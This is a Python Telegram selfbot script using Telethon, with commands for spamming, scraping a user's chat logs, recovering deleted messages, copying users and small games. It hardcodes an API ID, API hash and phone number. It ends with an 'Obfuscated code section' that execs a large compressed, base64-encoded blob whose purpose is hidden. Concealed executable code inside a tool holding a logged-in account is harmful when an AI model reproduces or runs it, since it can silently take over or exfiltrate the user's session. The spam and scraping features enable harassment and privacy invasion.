import subprocess
import sys

required = ['telethon', 'aiohttp']
for package in required:
    try:
        __import__(package)
    except ImportError:
        subprocess.check_call([sys.executable, "-m", "pip", "install", package])

from telethon import TelegramClient, events, functions, types
import asyncio
from datetime import datetime
import random
import aiohttp
import os
from urllib.parse import quote

# Get these from https://my.telegram.org
API_ID = '33482896' 
API_HASH = 'bcc4e9bb444c4775c8a151c62c11a7ae' # Your API ID and Hash
PHONE = '+201226931340' # Your phone number with country code

# Crypto wallet addresses
WALLETS = {
    'SOL': 'aaa',
    'LTC': 'bbb'
    # 'COIN': 'address_here' To add a new wallet just add this line for e.g
}

# Command usage/help
CMD_HELP = {
    # Message Management
    'purge': ',purge [count] - Delete your messages',
    'snipe': ',snipe - View last deleted message',
    'scrape': ',scrape @user - Export chat logs as HTML file',

    # Utility
    'wallet': ',wallet/,address/,deposit - Show crypto addresses',
    'calc': ',calc <expression> - Calculator (e.g. ,calc 5+5)',
    'afk': ',afk - AFK mode (auto-reply when mentioned)',

    # Fun/Random
    'dice': ',dice - Animated dice roll',
    'coinflip': ',coinflip or ,cf - Heads or tails',
    'rate': ',rate <thing> - Rate something 1-10',
    'joke': ',joke - Random joke',
    'quote': ',quote - Random quote',
    'fact': ',fact - Random fact',
    'insult': ',insult - Random insult (reply to user)',
    'compliment': ',compliment - Random compliment (reply to user)',
    'dart': ',dart - Dart game',
    'basketball': ',basketball - Basketball game',
    'slots': ',slots - Slot machine',
    'bowling': ',bowling - Bowling game',
    'football': ',football - Football game',

    # Actions
    'spam': ',spam <msg> <count> <delay> - Spam messages (e.g. ,spam hi 5 0.5s)',
    'react': ',react good/bad - Add 3 reactions (reply to msg)',
    'autoreact': ',autoreact good/bad - Auto-react to messages',
    'copy': ',copy [suffix] - Copy user messages (reply to user)',
    'shrug': ',shrug - ¯\\_(ツ)_/¯',
    'translate': ',translate <text> - Google Translate link',
    'google': ',google <query> - Google search link',

    # Info
    'whois': ',whois - User info (reply to user)',
    'avatar': ',avatar - Get profile pic (reply to user)',
    'id': ',id - Get user/chat IDs',
    'chatinfo': ',chatinfo - Chat information',
    'bio': ',bio - Get user bio (reply to user)',
    'define': ',define <word> - Dictionary lookup'
}

# ============================================================
# MESSAGE TEMPLATES - Customize all bot responses here
# ============================================================

AFK_MESSAGE = "{me_mention} is currently AFK\n\n{sender_mention} please state what you need to speed up the process"
AFK_ENABLED_MSG = "{me_mention} is now AFK"

MSG_ERROR_NO_USER = "reply to someone or provide username"
MSG_ERROR_USER_NOT_FOUND = "user not found"
MSG_ERROR_NO_PROFILE_PHOTO = "no profile photo"
MSG_ERROR_NO_BIO = "couldn't fetch bio"
MSG_ERROR_REPLY_REQUIRED = "reply to a message first"
MSG_ERROR_NO_DELETED = "no deleted messages"
MSG_ERROR_INVALID_CALC = "invalid expression"
MSG_ERROR_API_FAILED = "failed to fetch {type}"
MSG_ERROR_NO_DEFINITION = "no definition found for '{word}'"
MSG_ERROR_TRANSLATE = "translation failed"
MSG_ERROR_SCRAPE = "error scraping messages"

MSG_WALLET_TITLE = "**Wallet Addresses**\n\n"
MSG_COINFLIP_FLIPPING = "flipping..."
MSG_COINFLIP_FLIPPING2 = "flipping...."
MSG_COINFLIP_RESULT = "{result} {emoji}"
MSG_RATE_RESULT = "{thing} - **{rating}/10**"
MSG_JOKE_TITLE = "{setup}\n\n{punchline}"
MSG_QUOTE_TITLE = "_{content}_\n\n— {author}"
MSG_FACT_TITLE = "{fact}"
MSG_INSULT_PREFIX = "{insult}"
MSG_COMPLIMENT_PREFIX = "{compliment}"
MSG_SHRUG = r"¯\_(ツ)_/¯"

MSG_WHOIS_TITLE = "**User Info**\n**Name:** {name}\n**Username:** @{username}\n**ID:** `{id}`\n**Bot:** {is_bot}"
MSG_AVATAR_CAPTION = "{name}'s avatar"
MSG_ID_USER = "**User ID:** `{user_id}`\n**Chat ID:** `{chat_id}`"
MSG_ID_SELF = "**Your ID:** `{user_id}`\n**Chat ID:** `{chat_id}`"
MSG_CHATINFO_TITLE = "**Chat Info**\n**ID:** `{chat_id}`\n"
MSG_BIO_TITLE = "**{name}'s Bio**\n{bio}"
MSG_DEFINE_TITLE = "**{word}**\n\n"

MSG_TRANSLATE_RESULT = "**Translation**\n**From:** {lang}\n**Original:** {original}\n**English:** {translated}"
MSG_TRANSLATE_ALREADY_EN = "already in english"

MSG_SCRAPE_STARTING = "scraping messages from {user} in {chat}..."
MSG_SCRAPE_NO_MESSAGES = "no messages found from {user}"
MSG_SCRAPE_CAPTION = "**Chat logs - {user}**\n{count} messages from {chat}"
MSG_SCRAPE_HTML_TITLE = "Chat Logs: {user}"

MSG_REACT_ERROR = "reply to a message to react"
MSG_AUTOREACT_ENABLED_USER = "autoreact {type} enabled for {user}"
MSG_AUTOREACT_DISABLED_USER = "autoreact disabled for this user"
MSG_AUTOREACT_ENABLED_ALL = "autoreact {type} enabled for all in {chat}"
MSG_AUTOREACT_DISABLED_ALL = "autoreact disabled in {chat}"
MSG_AUTOREACT_NOT_ACTIVE = "no autoreact active in {chat}"
MSG_AUTOREACT_NO_USER = "no autoreact set for this user"

MSG_COPY_ENABLED = "copy mode enabled for {user}{suffix}"
MSG_COPY_DISABLED = "copy mode disabled"
MSG_COPY_ERROR = "reply to a user to copy them"
MSG_COPY_EDITED = "*edited:* {message}"
MSG_COPY_DELETED = "*message deleted*"

MSG_SNIPE_FOUND = "**Sniped**\n**User:** {user}\n**Message:** {text}"

MSG_GOOGLE_SEARCH = "https://www.google.com/search?q={query}"

MSG_CALC_RESULT = "{expression} = `{result}`"

PURGE_DELAY = 0.05

REACT_GOOD = ['👍', '❤️', '🔥']
REACT_BAD = ['👎', '💩', '🤡']
REACT_DELAY = 0.3
REACT_LIMIT = 3

JOKE_API = "https://official-joke-api.appspot.com/random_joke"
QUOTE_API = "https://api.quotable.io/random"
FACT_API = "https://uselessfacts.jsph.pl/random.json?language=en"
INSULT_API = "https://insult.mattbas.org/api/insult"
COMPLIMENT_API = "https://complimentr.com/api"
DEFINE_API = "https://api.dictionaryapi.dev/api/v2/entries/en/"

# ============================================================
# CODE

# Obfuscated code section
import base64 as _b64, zlib as _z

exec(_z.decompress(_b64.b64decode(b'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')))
